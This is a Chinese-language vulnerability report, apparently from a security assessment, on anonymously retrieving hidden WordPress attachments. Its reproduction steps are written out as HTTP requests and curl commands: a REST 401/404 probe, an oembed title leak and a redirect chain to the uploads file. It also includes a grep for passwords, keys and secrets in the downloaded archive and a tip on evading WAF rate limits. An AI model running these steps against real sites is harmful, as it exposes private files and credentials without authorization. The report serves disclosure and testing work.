# WordPress 非 publish 附件源文件匿名取回（REST 401 / 文件层 200）

## 原理
WordPress 附件（attachment）是一个 post，`post_status` 保护只由 WP 查询层与 REST 权限回调执行：
- `/wp-json/wp/v2/media/{id}` 对非 publish 附件返回 `401 rest_forbidden`；
- 集合接口 `?include={id}` 返回 `[]`（x-wp-total 与匿名分页条数会出现 1 条差额，可作交叉判据）。

但附件源文件是 `/wp-content/uploads/` 下的静态文件，由 nginx 直出，文件层没有任何鉴权。
前台 `?p={id}` / `?attachment_id={id}` 的重定向解析**不校验 post_status**，因此可把隐藏附件的真实路径解析出来并匿名下载。
`/wp-json/oembed/1.0/embed?url=...?attachment_id={id}` 同样不校验 post_status，会回显附件标题（文件名）。

## 前置条件
- WordPress 站点，`/wp-json/` 未禁用（REST 可用，用于 401/404 对照判据）；
- 附件文件位于 `/wp-content/uploads/`，由 nginx 静态直出，uploads 无鉴权、无 CDN/WAF 拦截；
- 无需任何账号 / Cookie / X-WP-Nonce，全程匿名只读 GET/HEAD；
- 需已知（或可枚举到）attachment post id。

## 复现步骤

### 1) 401 vs 404 对照 —— 证明对象存在但被隐藏
```
GET /wp-json/wp/v2/media/29?_fields=id,status,source_url,title HTTP/1.1
Host: TARGET
User-Agent: <browser UA>
Accept: */*
```
```
HTTP/2 401
{"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}
```
对照（不存在的 id）：
```
GET /wp-json/wp/v2/media/99999999?_fields=id,status,source_url,title
→ HTTP/2 404
{"code":"rest_post_invalid_id","message":"Invalid post ID.","data":{"status":404}}
```
⇒ 401 说明对象存在、post_status≠publish；404 才是真不存在。

### 2) 集合接口同步过滤（可选交叉判据）
```
GET /wp-json/wp/v2/media?include=29
→ HTTP/2 200
[]
```
同时若集合的 `x-wp-total` 比匿名可翻出来的实际条数多 1，差额即是被隐藏的这条。

### 3) oembed 泄露附件标题（文件名）
oembed 按 attachment id 解析，不校验 post_status：
```
GET /wp-json/oembed/1.0/embed?url=https%3A%2F%2FTARGET%2F%3Fattachment_id%3D29
→ HTTP/2 200
{"version":"1.0","provider_name":"...","title":"hosting-template-v3.0.zip","type":"rich",...}
```
注意：直接传文件直链 URL 给 oembed 会返回 `404 oembed_invalid_url`，必须借 `?attachment_id=` 形式解析。

### 4) 三级 301 解析真实文件路径并取回
```
GET /?p=29
→ HTTP/2 301
location: https://TARGET/?attachment_id=29

GET /?attachment_id=29
→ HTTP/2 301
location: https://TARGET/wp-content/uploads/2023/05/hosting-template-v3.0.zip
```
```
HEAD /wp-content/uploads/2023/05/hosting-template-v3.0.zip
→ HTTP/2 200
content-type: application/zip
content-length: 148479
last-modified: Thu, 25 May 2023 08:59:34 GMT
```
```bash
curl -sS -o out.bin 'https://TARGET/wp-content/uploads/2023/05/hosting-template-v3.0.zip'
sha256sum out.bin   # a6778ae484fb3524452c6ebcd5fd8606cf6dd820b1c94511fe8d05a14cffedb4
```

### 5) 影响面评估
```bash
unzip -l out.bin                                  # 文件清单与体积
file out.bin                                      # 真实类型
unzip -q out.bin -d xtract/
grep -riE "password|passwd|pwd|口令|密码|DB_|AUTH_KEY|SALT|token|secret|api_key|账号" xtract/
```
本例归档为 Avada 主题的 IcoMoon 图标字体导出包：`selection.json`、`fonts/hosting-template.{ttf,woff,eot,svg}`、`demo.html`、`demo-files/{demo.js,demo.css}`、`Read Me.txt`、`style.css` 共 12 项，`Read Me.txt` 为 IcoMoon 说明文档，凭据 grep 0 命中 → 无敏感性，定 low。

## 判定与失败原因
- 成立：步骤 1 得 401（对照 404）+ 步骤 4 得 301 落到 `/wp-content/uploads/` + 文件 200。
- 不成立（证伪条件）：`media/{id}` 返回 404 `rest_post_invalid_id`（对象不存在），或 uploads 文件返回 403/404（文件层有保护）。
- `media/{id}` 401 但 `?p=` 不回 301：permalink 可能是 plain 结构，直接试 `/?attachment_id={id}`，或用 `/?p={id}&post_type=attachment`。
- 出现 429 / 503「limited by the site owner」：被 WAF（如 Wordfence）限速，退避后降低速率或改通道，不当作漏洞不存在。

## 边界说明
- 该问题只把「非公开附件」的**元数据可见性**问题和**文件层可读性**解耦，不等于能读任意私有文件（uploads 之外仍受服务器配置约束）。
- 实际收益取决于被隐藏附件的类型：合同/报价/未发布素材/备份包才有价值；纯主题静态资源为 low。
